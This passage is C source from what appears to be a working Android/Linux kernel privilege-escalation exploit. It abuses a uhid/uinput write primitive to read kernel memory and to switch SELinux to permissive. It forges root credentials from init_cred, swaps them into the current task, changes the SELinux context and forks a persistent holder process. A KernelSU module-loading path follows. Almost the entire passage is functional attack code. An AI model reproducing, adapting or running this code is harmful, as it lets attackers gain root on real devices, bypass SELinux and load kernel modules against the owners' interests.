            printf("[!] uinput trigger unavailable; pad chain fallback\n");
            PLOG("uinput setup failed; pad chain fallback\n");
        }

        /* 3. __per_cpu_offset[cpu]: per-cpu arenas are not slab objects.
         * Read only the selected CPU's entry (8 bytes), so devices with
         * more than 8 CPUs never index past a fixed array.  The uinput
         * read keeps the short-copy path so a stale slab target can never
         * trip hardened usercopy. */
        if (read_static(&pa, SYM_PER_CPU_OFFSET + slide +
                             8ULL * (unsigned long long)cpu,
                        prev, buf, 8, spray_n) < 0)
            abort_armed_and_park("__per_cpu_offset read failed");
        per_cpu_off = *(unsigned long long *)buf;
        memcpy(prev, buf, 8);
        if (!is_kptr(SYM_RUNQUEUES + slide + per_cpu_off))
            abort_armed_and_park("per-cpu offset invalid");
        printf("[+] cpu%d runqueue %#llx\n", cpu,
               SYM_RUNQUEUES + slide + per_cpu_off);

        /* 4. init_cred: statically readable, template for the forgery. */
        ic = INIT_CRED_ADDR + slide;
        if (read_static(&pa, ic, prev, buf, CRED_SIZE, spray_n) < 0)
            abort_armed_and_park("init_cred read failed");
        memcpy(prev, buf, sizeof(prev));
        memcpy(icred, buf, CRED_SIZE);
        if (*(uint32_t *)(icred + 8) != 0 ||
            !is_kptr(*(unsigned long long *)(icred + CR_SECURITY)) ||
            !is_kptr(*(unsigned long long *)(icred + CR_USER)) ||
            !is_kptr(*(unsigned long long *)(icred + CR_USER_NS)))
            abort_armed_and_park("init_cred content unexpected");
        printf("[+] init_cred security=%#llx user=%#llx ns=%#llx cap=%#llx\n",
               *(unsigned long long *)(icred + CR_SECURITY),
               *(unsigned long long *)(icred + CR_USER),
               *(unsigned long long *)(icred + CR_USER_NS),
               *(unsigned long long *)(icred + CR_CAP_EFF));

        /* 5. Current task from rq->curr of the CPU we are pinned to: the
         * copy runs inside our own read() syscall on that CPU, so the
         * scheduler has rq->curr == us for the whole copy. */
        {
            cpu_set_t set;
            CPU_ZERO(&set);
            CPU_SET(cpu, &set);
            sched_setaffinity(0, sizeof(set), &set);
        }
        rqv = SYM_RUNQUEUES + slide + per_cpu_off;
        ok = 0;
        for (i = 0; i < 3 && !ok; i++) {
            if (read_static(&pa, rqv + RQ_OFF_CURR, prev, buf, 32,
                            spray_n) < 0)
                continue;
            task = *(unsigned long long *)buf;
            idle = *(unsigned long long *)(buf + RQ_OFF_IDLE - RQ_OFF_CURR);
            if (is_kptr(task) && task != idle) {
                memcpy(prev, buf, sizeof(prev));
                ok = 1;
            }
        }
        if (!ok)
            abort_armed_and_park("rq->curr read failed");
        printf("[+] task %#llx (idle %#llx)\n", task, idle);
        PLOG("task=%#llx idle=%#llx\n", task, idle);

        /* 6. Task identity: drop a marker into task->comm and read it
         * back through prctl().  get_task_comm() strscpy_pad()s, so the
         * record's NUL at comm[1] hides code/value: the EV_PWR type byte
         * arriving in comm[0] is the proof, and a wrong task leaves the
         * name untouched.  No cred write happens on a guess. */
        {
            int marked = 0;
            int ufail = 0;
            memset(name, 0, sizeof(name));
            if (prctl(PR_GET_NAME, name, 0, 0, 0) != 0)
                abort_armed_and_park("cannot read own comm");
            if (name[0] == 0x16)
                abort_armed_and_park("comm already carries the marker");
            for (i = 0; i < 4 && !marked; i++) {
                int wrote = 0;

                memset(name, 0, sizeof(name));
                if (g_uchain && !ufail)
                    wrote = uchain_re(&pa, task + TS_OFF_COMM, EV_PWR,
                                      (unsigned)(mark & 0xffff),
                                      (int)(mark >> 16)) == 0;
                else if (pc_write(&pa, task + TS_OFF_COMM,
                                  (unsigned)(mark & 0xffff),
                                  (int)(mark >> 16), spray_n) == 0)
                    wrote = 1;
                if (!wrote)
                    break;
                usleep(1000);
                if (prctl(PR_GET_NAME, name, 0, 0, 0) != 0)
                    continue;
                printf("[*] comm probe %d: %02x %02x %02x %02x\n", i + 1,
                       name[0], name[1], name[2], name[3]);
                if (name[0] == 0x16 && name[1] == 0x00)
                    marked = 1;
                if (!marked && g_uchain && !ufail) {
                    PLOG("uinput comm miss; pad fallback\n");
                    ufail = 1;
                }
            }
            if (ufail)
                g_uchain = 0;
            if (!marked) {
                abort_armed_and_park("comm marker did not land; "
                                     "task pointer unverified");
            }
        }
        printf("[+] task pointer verified through comm\n");
        PLOG("task verified\n");

        /* 7. SELinux permissive.  Eight zero bytes at selinux_state also
         * clear initialized: with the policy "not initialized"
         * security_context_to_sid() only knows the initial SID names and
         * falls back to SECINITSID_KERNEL, so a later setcon would write
         * the kernel SID straight back.  The initialized byte is restored
         * with an EV_ABS 4-byte store right before setcon (step 11). */
        sel = SYM_SELINUX_STATE + slide + SEL_ENF_OFF;
        ok = 0;
        {
            int ufail = 0;

            /* Read-modify-write.  This kernel stores selinux_state as a
             * bitfield: bit0 enforcing, bit1 initialized, bits2.. policycap.
             * Zeroing the word (the 6.12 recipe) clears "initialized", which
             * leaves the *running* system unstable -- if the exploit then
             * aborts early, system_server dies minutes later and the device
             * looks half-dead.  Clear only the enforcing bit instead. */
            /* Save the full 12-byte head of selinux_state before zeroing it.
             * Layout (BTF, this kernel): +0 enforcing, +1 initialized,
             * +2 policycap[8] (so +4 is policycap[2] = EXTSOCKCLASS),
             * +10 android_netlink_route, +11 android_netlink_getneigh.
             * The kernel classifies sockets from this *runtime* copy while
             * selinuxfs reports the *policy* copy, so clearing it silently
             * breaks PF_QIPCRTR -> qipcrtr_socket mapping and vendor HALs get
             * socket:create denials.  Save now, restore after setcon. */
            {
                int cls = qrtr_class_probe();

                printf("[sel] qrtr class before = %s\n",
                       cls == 2 ? "qipcrtr_socket" :
                       cls == 1 ? "generic socket" : "unknown");
                fflush(stdout);
                PLOG("qrtr class before=%d\n", cls);
            }
            /* Record just enough state for the abort path to restore the
             * head if anything below fails (setcon EFAULT etc.). */
            g_abort_pa = &pa;
            g_abort_sel = sel;
            g_abort_spray_n = spray_n;
            memcpy(g_abort_prev, prev, sizeof(g_abort_prev));
            g_abort_armed = 1;

            g_sel_orig_ok = 0;
            {
                unsigned w[3], got = 0;
                int k;

                /* Three independent 4-byte reads: a single 12-byte read comes
                 * back with garbage in words 1 and 2 on this kernel.  Every
                 * byte here is a bool, so anything outside {0,1} is junk. */
                /* Static object, three words in a row: equal bytes are
                 * expected, so the stale-window test must not reject them. */
                g_read_allow_same = 1;
                for (k = 0; k < 3; k++) {
                    memset(buf, 0, 16);
                    if (read_static(&pa, sel + 4 * k, prev, buf, 4,
                                    spray_n) == 0) {
                        memcpy(&w[k], buf, 4);
                        got++;
                    } else
                        w[k] = 0xdeadbeefu;
                }
                g_read_allow_same = 0;
                g_sel_orig  = w[0];
                g_sel_orig2 = w[1];
                g_sel_orig3 = w[2];
                printf("[sel] raw = %#x %#x %#x (got %u/3)\n",
                       w[0], w[1], w[2], got);
                PLOG("sel raw %#x %#x %#x got=%u\n", w[0], w[1], w[2], got);

                /* Sanity: all 12 bytes must be 0 or 1.  If not, fall back to
                 * the boot-time constant (enforcing/initialized, every policy
                 * capability set, both android netlink bits set). */
                {
                    int sane = 1, j;
                    unsigned char *pb = (unsigned char *)w;

                    for (j = 0; j < 12; j++)
                        if (pb[j] > 1)
                            sane = 0;
                    if (w[0] == 0xdeadbeefu || w[1] == 0xdeadbeefu ||
                        w[2] == 0xdeadbeefu)
                        sane = 0;
                    if (!sane) {
                        /* Not a real head: do NOT pretend it is one.  Keep only
                         * word 0 (the one that carries enforcing/initialized)
                         * and let the restore write nothing else.  Guessing
                         * policycap[] is strictly worse than leaving it alone:
                         * the values come from the loaded policy, not from a
                         * constant, so no constant can be right. */
                        g_sel_orig_ok = 0;
                        g_sel_word_mask = 1;
                        g_sel_orig  = 0x01010101u;
                        g_sel_orig2 = 0;
                        g_sel_orig3 = 0;
                        printf("[sel] raw implausible -> word0 only, policycap left untouched\n");
                        PLOG("sel raw implausible, mask=1 (word0 only)\n");
                    } else {
                        g_sel_orig_ok = 1;
                        g_sel_word_mask = 7;
                    }
                }
            }

            for (i = 0; i < 4 && !ok; i++) {
                int wrote = 0;

                printf("[step] permissive try %d\n", i + 1);
                /* LOAD-BEARING: byte +1 (initialized) is cleared ON PURPOSE.
                 *
                 * The cred swap leaves real_cred[6..7] holding the record's
                 * EV_PWR type word, i.e. a non-canonical pointer, until step
                 * 10 repairs it.  Every SELinux hook on the syscalls made in
                 * that window starts with
                 *     if (!selinux_initialized(state)) return 0;
                 * so with initialized == 0 they all early-return and never
                 * dereference __task_cred().  Keeping initialized == 1 (a
                 * "safer looking" read-modify-write) makes those hooks live,
                 * they call current_sid() -> __task_cred(), and the box panics
                 * in the window -- measured 2026-12-02: RMW build crashed 9/9
                 * at step 10 while this exact recipe passes.
                 * Step 11 restores initialized by offset right before setcon.
                 *
                 * Minimal footprint: only bytes 0 and 1 may change.
                 *   +0 0x01010000 -> enforcing=0, initialized=0,
                 *                    policycap[0]=policycap[1]=1 (boot value)
                 *   +4 0x01000001 -> boot value, keeps policycap[2]
                 *                    (EXTSOCKCLASS) set
                 * Zeroing these words instead breaks PF_QIPCRTR class
                 * mapping and takes vendor audio down on the next restart. */
                /* Both stores go through the defuzz helper: +12 on
                 * selinux_state is policycap[10] (6.18) or an android netlink
                 * bit on other layouts, and a non-zero fuzz dword makes
                 * input_handle_abs_event() drop the store silently.  See
                 * uchain_abs_defuzz(). */
                if (g_uchain && !ufail) {
                    if (uchain_abs_defuzz(&pa, sel, 0, (int)0x01010000u) == 0 &&
                        uchain_abs_defuzz(&pa, sel + 4, 0,
                                          (int)0x01000001u) == 0)
                        wrote = 1;
                } else if (pchain_abs_defuzz(&pa, sel, 0,
                                              (int)0x01010000u, spray_n) == 0 &&
                           pchain_abs_defuzz(&pa, sel + 4, 0,
                                             (int)0x01000001u, spray_n) == 0) {
                    spray_drain();
                    wrote = 1;
                }
                if (!wrote)
                    break;
                usleep(1000);
                if (selinux_enforce_now() == 0)
                    ok = 1;
                PLOG("permissive try %d enforce=%d ufail=%d\n", i + 1,
                     selinux_enforce_now(), ufail);
                if (!ok && g_uchain && !ufail) {
                    printf("[!] uinput chain miss; pad chain fallback\n");
                    PLOG("uinput chain miss; pad fallback\n");
                    ufail = 1;
                }
            }
            if (ufail)
                g_uchain = 0;
        }
        if (!ok)
            abort_armed_and_park("selinux_state write did not land");
        printf("[+] SELinux permissive (policy live)\n");
        PLOG("selinux off\n");
        /* Protect the holder (and this shell) from the only unsolicited
         * holder death besides shutdown: lmkd/OOM.  Written while
         * permissive, inherited across the coming fork(). */
        {
            char ob[16];
            int fd = open("/proc/self/oom_score_adj",
                          O_WRONLY | O_CLOEXEC);
            if (fd >= 0) {
                (void)!write(fd, "-1000", 5);
                close(fd);
            }
            memset(ob, 0, sizeof(ob));
            fd = open("/proc/self/oom_score_adj", O_RDONLY | O_CLOEXEC);
            if (fd >= 0) {
                (void)!read(fd, ob, sizeof(ob) - 1);
                close(fd);
            }
            printf("[*] oom_score_adj=%d\n", atoi(ob));
            PLOG("oom_score_adj=%d\n", atoi(ob));
        }

        /* 8. Forge the cred inside the anchor input_buf. */
        {
            unsigned long long usage = 0x70000000ULL;
            memcpy(g_cred_blob, icred, CRED_SIZE);
            memcpy(g_cred_blob, &usage, 8);
            memset(g_cred_blob + CR_RCU_OFF, 0, CR_RCU_SIZE);
            g_cred_blob_on = 1;
        }
        fake = base + UHID_DATA_OFF + C_OFF_FAKE;
        printf("[+] forged cred %#llx (usage 0x70000000)\n", fake);
        PLOG("fake cred=%#llx\n", fake);

        /* P0: refuse the pointer swap unless the uinput chain is armed.
         *
         * Swapping cred/real_cred requires writing a 6-byte record at
         * task+TS_OFF_CRED-2, whose mandatory EV_PWR type word lands on
         * real_cred[6..7] and leaves a non-canonical pointer until step 10
         * repairs it.  On the uinput chain that window is 8-10 syscalls and
         * has never been observed to be preempted; on the pad chain it is
         * 600-700 syscalls that themselves call sched_getaffinity() ->
         * __task_cred() -> dereference of the corrupted pointer, i.e. a
         * guaranteed kernel panic (field: oplus_mm_common_hook+0xc4,
         * paging request at 0x0016ff88...).  There is no way to verify the
         * repair write either (task_struct is not usercopy-readable), so the
         * only safe rule is to not start. */
        if (!g_uchain) {
            printf("[!] pad chain cannot carry the cred swap; refusing\n");
            PLOG("refuse swap: pad chain (g_uchain=0)\n");
            abort_armed_and_park("cred swap needs the uinput chain");
        }

        /* 9. Swap task->cred: the record at cred-2 stores fake[0..5] at
         * task+2304 and puts its type word on real_cred[6..7].  The
         * uinput path injects one EV_PWR event; the D fake is rewritten
         * in the anchor first, so no reclaim is involved. */
        ok = 0;
        {
            int ufail = 0;

            for (i = 0; i < 5 && !ok; i++) {
                int wrote = 0;

                if (g_uchain && !ufail)
                    wrote = uchain_re(&pa, task + TS_OFF_CRED - 2, EV_PWR,
                                      (unsigned)(fake & 0xffff),
                                      (int)((fake >> 16) & 0xffffffff)) == 0;
                else if (pc_write(&pa, task + TS_OFF_CRED - 2,
                                  (unsigned)(fake & 0xffff),
                                  (int)((fake >> 16) & 0xffffffff),
                                  spray_n) == 0)
                    wrote = 1;
                if (!wrote)
                    break;
                usleep(1000);
                printf("[*] swap %d: uid=%u gid=%u\n", i + 1,
                       (unsigned)getuid(), (unsigned)getgid());
                PLOG("swap %d uid=%u gid=%u\n", i + 1, (unsigned)getuid(),
                     (unsigned)getgid());
                if (getuid() == 0 && getgid() == 0)
                    ok = 1;
                if (!ok && g_uchain && !ufail) {
                    printf("[!] uinput chain miss; pad chain fallback\n");
                    PLOG("uinput swap miss; pad fallback\n");
                    ufail = 1;
                }
            }
            if (ufail)
                g_uchain = 0;
        }
        if (!ok)
            abort_armed_and_park("cred swap did not land");
        /* No capget here: it reads __task_cred() = real_cred, which still
         * carries the record's type word until the repair below. */

        /* 10. Restore real_cred[6..7] = 0xffff.  The EV_ABS store writes
         * four bytes at cred-2: 0xffff for real_cred, fake[0..1] back
         * over cred[0..1] (idempotent).  This window is the most
         * panic-sensitive one; the uinput path keeps it to one event. */
        {
            int val = (int)((((unsigned long long)fake & 0xffff) << 16) |
                            0xffff);
            for (i = 0; i < 3; i++) {
                if (g_uchain) {
                    if (uchain_re(&pa, task + TS_OFF_REAL_CRED + 6, EV_ABS,
                                  0, val) < 0)
                        break;
                } else {
                    if (pchain_re(&pa, task + TS_OFF_REAL_CRED + 6, EV_ABS,
                                  0, val, spray_n) < 0)
                        break;
                    spray_drain();
                }
            }
        }

        /* Breadcrumb placed AFTER the repair: real_cred is valid again, so a
         * syscall here is safe.  A crashed run now tells us whether it died
         * in step 10 (log ends at "swap N") or in 10b (log ends here). */
        PLOG("step10 done\n");

        /* 10b. Make cred == real_cred.  A record at real_cred-2 writes
         * fake[0..5] over real_cred[0..5] and drops its type word
         * (0x0016) on ptracer_cred[6..7], which is unused while the task
         * is not traced; real_cred[6..7] keeps the 0xffff restored in
         * step 10, so the pointer completes cleanly.  capget reads
         * __task_cred() (real_cred), so it is a safe probe here: full
         * caps means the store took, zero means a miss and a retry. */
        {
            int landed = 0;
            int ufail = 0;

            for (i = 0; i < 4 && !landed; i++) {
                int wrote = 0;

                eff = 0;
                if (g_uchain && !ufail)
                    wrote = uchain_re(&pa, task + TS_OFF_REAL_CRED - 2,
                                      EV_PWR, (unsigned)(fake & 0xffff),
                                      (int)((fake >> 16) & 0xffffffff)) == 0;
                else if (pc_write(&pa, task + TS_OFF_REAL_CRED - 2,
                                  (unsigned)(fake & 0xffff),
                                  (int)((fake >> 16) & 0xffffffff),
                                  spray_n) == 0)
                    wrote = 1;
                if (!wrote)
                    break;
                usleep(1000);
                if (probe_caps(&eff) == 0 && (eff & CAP_LOW_MASK) != 0)
                    landed = 1;
                printf("[*] real_cred probe %d: cap_effective=%#llx\n",
                       i + 1, eff);
                PLOG("real_cred probe %d eff=%#llx ufail=%d\n", i + 1, eff,
                     ufail);
                if (!landed && g_uchain && !ufail) {
                    printf("[!] uinput chain miss; pad chain fallback\n");
                    PLOG("uinput real_cred miss; pad fallback\n");
                    ufail = 1;
                }
            }
            if (ufail)
                g_uchain = 0;
            if (!landed)
                abort_armed_and_park("real_cred did not take the forged cred");
            printf("[+] cred == real_cred (cap_effective=%#llx)\n", eff);
        }

        /* 11. setcon while still permissive.  The kernel takes the
         * LSM_ATTR_CURRENT path of selinux_lsm_setattr: prepare_creds()
         * copies the forged cred into a fresh cred_jar object with a
         * regular lsm_cred_alloc() blob, sets its sid to the one resolved
         * from the string, and commit_creds() installs it -- legal because
         * 9b made cred == real_cred.  The forged cred is replaced by a
         * normal, LSM-allocated shell-domain cred. */
        {
            char cur[64];
            int fd;
            ssize_t wr = -1;
            int live = 0;

            /* 11-0. The swap phase deliberately ran with initialized=0:
             * with the policy "live", every syscall of the kernel-SID
             * process is audited under permissive and the spray timing
             * drifts (it panicked the swap fire).  Restore the byte now,
             * right before setcon needs security_context_to_sid() to
             * consult the policy.  {enforcing=0, initialized=1} is
             * little-endian 0x00000100. */
            for (i = 0; i < 3 && !live; i++) {
                /* Same defuzz hazard as the permissive write above. */
                if (g_uchain) {
                    if (uchain_abs_defuzz(&pa, sel, 0,
                                          (int)sel_restore_word()) < 0)
                        break;
                } else {
                    if (pchain_abs_defuzz(&pa, sel, 0,
                                          (int)sel_restore_word(), spray_n) < 0)
                        break;
                }
                usleep(1000);
                /* Short read: the anchor outq currently points at a
                 * kmalloc-2k input_dev (grab verification).  If this
                 * chain write misses, a full-length copy would hit
                 * hardened usercopy on that slab object and abort. */
                {
                    /* B1 (env-gated): read back through the SAME chain that
                     * wrote.  The pad-chain read below can miss while the
                     * uinput write landed, which turns a good run into a
                     * bogus "initialized byte restore failed" abort. */
                    /* Default is now the SAME chain that wrote.  Measured on
                     * 6.6 (high-N probe, same boot): uinput read 300/300 hits,
                     * pad-chain read only 54/200 -- so the pad read makes the
                     * restore look failed when the write actually landed
                     * (that was the "initialized byte restore failed" abort,
                     * ~12% of runs).  CVE99491_UCHAIN_READ=0 restores the old
                     * behaviour for A/B. */
                    int rd = (g_uchain && !getenv("CVE99491_UCHAIN_READ"))
                                 ? uchain_read(&pa, sel, prev, buf, 8)
                                 : pchain_read_n(&pa, sel, prev, buf, 8,
                                                 spray_n);

                    if (rd != 0)
                        continue;
                    memcpy(prev, buf, 8);
                    printf("[*] state %d: %02x %02x %02x %02x %02x %02x\n",
                           i + 1, buf[0], buf[1], buf[2], buf[3], buf[4],
                           buf[5]);
                    PLOG("state %02x %02x %02x %02x\n", buf[0], buf[1],
                         buf[2], buf[3]);
                    /* selinux_state is a bitfield on 6.6+Qualcomm:
                     * bit0 enforcing, bit1 initialized.  Accept the
                     * bitfield encoding (enforcing clear, initialized set)
                     * as well as the byte layout used by 6.12. */
                    /* Layout-agnostic: 6.6 packs enforcing@+0 / initialized@+1,
                     * older layouts may have checkreqprot@+1 and
                     * initialized@+2.  Judging by the profile offsets keeps
                     * both working; the old bitmask test silently "passed"
                     * while initialized stayed 0. */
                    {
                        int eo = (int)g_prof.selinux_enforcing_off;
                        int io = (int)g_prof.selinux_initialized_off;

                        if (eo >= 0 && eo < 8 && io >= 0 && io < 8 &&
                            buf[io] != 0 && buf[eo] == 0)
                            live = 1;
                    }
                }
            }
            if (!live)
                abort_armed_and_park("initialized byte restore failed");

            fd = open("/proc/self/attr/current", O_WRONLY | O_CLOEXEC);
            if (fd >= 0) {
                wr = write(fd, SELINUX_SHELL, strlen(SELINUX_SHELL));
                close(fd);
            }
            printf("[*] setcon rc=%zd errno=%d\n", wr, errno);
            PLOG("setcon rc=%zd errno=%d\n", wr, errno);
            /* 计时：现场反馈"变慢了"时，这一行让比较变成数字而不是体感。 */
            printf("[*] elapsed_ms=%ld at setcon\n",
                   now_ms() - g_t_start_ms);
            PLOG("elapsed_ms=%ld at setcon\n", now_ms() - g_t_start_ms);
            if (wr != (ssize_t)strlen(SELINUX_SHELL))
                abort_armed_and_park("setcon rejected");
            memset(cur, 0, sizeof(cur));
            fd = open("/proc/self/attr/current", O_RDONLY | O_CLOEXEC);
            if (fd >= 0) {
                (void)!read(fd, cur, sizeof(cur) - 1);
                close(fd);
            }
            printf("[*] attr/current='%s'\n", cur);
            PLOG("current=%s\n", cur);
            if (!strstr(cur, SELINUX_SHELL))
                abort_armed_and_park("setcon did not reach the shell domain");

            /* Right after setcon, put the bitfield "initialized" bit back.
             * The 6.12-style constant used above leaves it clear (this kernel
             * packs enforcing+initialized into one byte), and a running system
             * whose policy looks "not initialized" is unstable: system_server
             * dies minutes later and a userspace reboot never completes.
             * Enforcing stays 0 so the late-load window keeps working; the
             * endgame restores enforcing through selinuxfs as before. */
            /* DEFAULT OFF.  Measured: restoring the bitfield "initialized" bit
             * (0x06) right after setcon makes KernelSU's late sepolicy patching
             * actually run, and doing that after zygote/system_server are up
             * leaves a half-patched policy: the framework then loses its binder
             * services (activity/package) within seconds and the manager dies
             * with a JNI fatal error.  With initialized left at 0 the patch
             * fails harmlessly ("sepol: cmd #N failed") and everything works.
             * Restoring is the DEFAULT: CVE99491_NO_SEL_RESTORE=1 skips it.
             * (The old comment here named a CVE99491_SEL_INITBIT switch that
             * never existed and claimed this was "DEFAULT OFF" -- both wrong.) */
            if (!getenv("CVE99491_NO_SEL_RESTORE")) {
                /* Put the whole 12-byte head back, minus the enforcing bit.
                 * This restores policycap[] (EXTSOCKCLASS and friends) and the
                 * android netlink bits, which the permissive step had zeroed.
                 * Without it every PF_QIPCRTR socket falls back to the generic
                 * socket class, vendor policies only allow qipcrtr_socket, and
                 * the audio HAL dies with QMI/QRTR EACCES on the next userspace
                 * restart -- the stuck-on-boot-screen failure. */
                /* Values observed on a clean boot of this exact kernel:
                 *   +0  0x01010101  enforcing=1 initialized=1 pc[0]=pc[1]=1
                 *   +4  0x01000001  pc[2]=EXTSOCKCLASS=1, pc[3]=0, pc[4]=0, pc[5]=1
                 *   +8  0x01010000  pc[6]=0, pc[7]=0, netlink_route=1, neigh=1
                 * We write these constants because reads after the permissive
                 * write come back as garbage on this kernel. */
                unsigned w[3];
                int okv = 0;

                /* Build the head from the values saved at the permissive step.
                 * Forcing initialized=1 and enforcing=0 by *offset* works on
                 * every layout (e.g. 6.6: +1, older layouts: +2); the old
                 * hard-coded 0x01010100 was 6.6-only.
                 *
                 * g_sel_word_mask decides how much of it we are allowed to
                 * write: 7 when the head was really read back, 1 when it was
                 * not.  Writing words 1 and 2 from a guess would overwrite
                 * policycap[] and the android netlink bits with values no
                 * constant can know -- see the declaration. */
                {
                    int eo = (int)g_prof.selinux_enforcing_off;
                    int io = (int)g_prof.selinux_initialized_off;
                    unsigned char *hb = (unsigned char *)w;

                    w[0] = g_sel_orig_ok ? g_sel_orig : 0x01010101u;
                    w[1] = g_sel_orig2;
                    w[2] = g_sel_orig3;
                    if (eo >= 0 && eo < 12) hb[eo] = 0;
                    if (io >= 0 && io < 12) hb[io] = 1;
                }
                printf("[sel] restore mask=%u (words %s)\n", g_sel_word_mask,
                       g_sel_word_mask == 7 ? "0,1,2" : "0 only");
                PLOG("sel restore mask=%u\n", g_sel_word_mask);

                for (i = 0; i < 3 && !okv; i++) {
                    int k, r = 0;

                    for (k = 0; k < 3; k++) {
                        if (!(g_sel_word_mask & (1u << k)))
                            continue;
                        /* Defuzz: see uchain_abs_defuzz(). */
                        if (g_uchain)
                            r = uchain_abs_defuzz(&pa, sel + 4 * k, 0,
                                                  (int)w[k]);
                        else
                            r = pchain_abs_defuzz(&pa, sel + 4 * k, 0,
                                                  (int)w[k], spray_n);
                        if (r < 0)
                            break;
                    }
                    if (r < 0)
                        continue;
                    usleep(1000);
                    memset(buf, 0, 32);
                    /* Read back word by word: a 12-byte chain read can exceed
                     * the target object and trip hardened usercopy. */
                    {
                        int rdok = 1;

                        /* selinux_state is a static .data object and the
                         * three words are read back to back, so a word equal
                         * to the previous read is the expected case, not a
                         * stale window. */
                        g_read_allow_same = 1;
                        for (int wi = 0; wi < 3; wi++) {
                            if (!(g_sel_word_mask & (1u << wi)))
                                continue;
                            if (read_static(&pa, sel + 4 * wi, prev,
                                            buf + 4 * wi, 4, spray_n) != 0) {
                                rdok = 0;
                                break;
                            }
                        }
                        g_read_allow_same = 0;
                        if (!rdok)
                            continue;   /* retry the whole write+read round */
                    }
                    {
                        unsigned a, b2, c;
                        int match = 1;

                        memcpy(&a, buf, 4);
                        memcpy(&b2, buf + 4, 4);
                        memcpy(&c, buf + 8, 4);
                        printf("[*] sel restored = %#x %#x %#x"
                               "  ext_sock_class_byte=%u\n",
                               a, b2, c, (b2 >> 0) & 0xff);
                        PLOG("sel restored %#x %#x %#x extsock=%u\n",
                             a, b2, c, (b2 >> 0) & 0xff);
                        /* Only the words we actually wrote are judged.  When
                         * the head was not read back, the old all-12-byte
                         * comparison could never pass, so okv stayed 0 and the
                         * run reported "head restored=0" forever (field: every
                         * 6.6 run since R30). */
                        if (a != w[0])
                            match = 0;
                        if ((g_sel_word_mask & 2) && b2 != w[1])
                            match = 0;
                        if ((g_sel_word_mask & 4) && c != w[2])
                            match = 0;
                        /* EXTSOCKCLASS is only assertable when word 1 is ours. */
                        if ((g_sel_word_mask & 2) && ((b2 >> 0) & 0xff) != 1)
                            match = 0;
                        if (match)
                            okv = 1;
                    }
                }
                printf("[*] selinux_state head restored=%d\n", okv);
                PLOG("sel head restored=%d\n", okv);
                {
                    int cls = qrtr_class_probe();

                    printf("[sel] qrtr class after = %s\n",
                           cls == 2 ? "qipcrtr_socket" :
                           cls == 1 ? "generic socket" : "unknown");
                    PLOG("qrtr class after=%d\n", cls);
                }
            }

            /* 11-1. Disarm the outq.  The kernel's struct uhid_device
             * holds struct uhid_event *outq[32]; uhid_char_release()
             * kfree()s every non-NULL slot.  The chain only ever writes
             * the first two slots (outq[0], outq[1] = 16 bytes) and the
             * queue is drained before the chain runs, so clearing +0..+15
             * covers every slot that can be non-NULL here.  Any change to
             * the queue depth or chain targets must revisit this
             * assumption.  Both the uinput and pad branches write the full
             * 16 bytes; this is the last outq operation before exec. */
            {
                int disarmed = 0;

                for (i = 0; i < 3 && !disarmed; i++) {
                    if (g_uchain) {
                        if (uchain_re(&pa, base + UHID_OUTQ_OFF, EV_ABS, 0,
                                      0) < 0)
                            continue;
                        if (uchain_re(&pa, base + UHID_OUTQ_OFF + 4,
                                      EV_ABS, 0, 0) < 0)
                            continue;
                        /* outq[1] must be NULL as well: every uhid fd is
                         * O_CLOEXEC, so the exec'd helper closing it runs
                         * uhid_char_release() and kfree()s each slot. */
                        if (uchain_re(&pa, base + UHID_OUTQ_OFF + 8,
                                      EV_ABS, 0, 0) < 0)
                            continue;
                        if (uchain_re(&pa, base + UHID_OUTQ_OFF + 12,
                                      EV_ABS, 0, 0) < 0)
                            continue;
                        disarmed = 1;
                    } else {
                        /* EV_SYN zero records store 8 bytes each: +0..+7
                         * and +8..+15 cover outq[0] and outq[1]. */
                        if (pchain_re(&pa, base + UHID_OUTQ_OFF, EV_SYN,
                                      SYN_REPORT, 0, spray_n) < 0) {
                            spray_drain();
                            continue;
                        }
                        spray_drain();
                        if (pchain_re(&pa, base + UHID_OUTQ_OFF + 8, EV_SYN,
                                      SYN_REPORT, 0, spray_n) < 0)
                            continue;
                        spray_drain();
                        disarmed = 1;
                    }
                }
                if (!disarmed)
                    abort_armed_and_park("outq disarm failed");
                printf("[+] outq disarmed\n");
                PLOG("outq disarmed\n");
                disarm_mark();
            }

            /* 11-2. back to enforcing through selinuxfs.  sel_write_enforce
             * runs its AVC check while enforcing is still 0 (permissive),
             * then stores exactly 1, so the global state ends clean.
             * CVE99491_KEEP_PERMISSIVE=1 is the explicit App opt-in to leave
             * the window open for the late-load handover; without it the
             * restore must be verified (a read failure / -1 is not success). */
            if (getenv("CVE99491_KEEP_PERMISSIVE")) {
                printf("[*] keep-permissive: enforce left at %d\n",
                       selinux_enforce_now());
                PLOG("keep permissive %d\n", selinux_enforce_now());
            } else {
                fd = open("/sys/fs/selinux/enforce", O_WRONLY | O_CLOEXEC);
                if (fd >= 0) {
                    (void)!write(fd, "1", 1);
                    close(fd);
                }
                printf("[*] getenforce now %d\n", selinux_enforce_now());
                PLOG("enforce=%d\n", selinux_enforce_now());
                if (selinux_enforce_now() != 1)
                    abort_armed_and_park("enforce restore failed");
            }
        }

        /* 12. Armed holder.  It keeps the anchor/pad descriptors (and
         * therefore the freed slot's chain) open after the shell exits,
         * records PARKED for this boot, and drops the runner's stdio. */
        {
            pid_t h = -1;

            for (int attempt = 0; attempt < 3 && h < 0; attempt++) {
                h = fork();
                if (h == 0)
                    park_holder();
                if (h < 0)
                    usleep(10000);
            }
            if (h < 0) {
                printf("[-] armed holder fork failed: %s\n",
                       strerror(errno));
                PLOG("armed holder fork failed: %s\n", strerror(errno));
                oracle_shutdown();
                (void)restore_enforcing_try();
                return 1;
            }
            printf("[+] armed holder pid %d\n", (int)h);
            {
                char hp[256];
                int hfd;
                snprintf(hp, sizeof(hp), "%s/HOLDER", g_run_dir);
                hfd = open(hp, O_WRONLY | O_CREAT | O_TRUNC | O_CLOEXEC, 0644);
                if (hfd >= 0) {
                    char hbuf[32];
                    int hn = snprintf(hbuf, sizeof(hbuf), "%d\n", (int)h);
                    if (hn > 0) (void)!write(hfd, hbuf, (size_t)hn);
                    close(hfd);
                } else {
                    PLOG("holder pid marker write failed: %s\n", strerror(errno));
                }
            }
        }

        if (ksu_mode) {
            int kret, eok = 0;
            char ctx[64] = "";
            unsigned long long caps = 0;
            int fdc, pre = 1;

            /* ksu_boot_inline() needs a real uid-0 process in the shell
             * domain with the full capability set before it loads a
             * module; verify all three instead of trusting the chain. */
            if (getuid() != 0 || geteuid() != 0) {
                printf("[-] ksu: uid precondition failed (uid=%u euid=%u)\n",
                       (unsigned)getuid(), (unsigned)geteuid());
                pre = 0;
            }
            if (probe_caps(&caps) != 0 ||
                (caps & CAP_FULL) != CAP_FULL) {
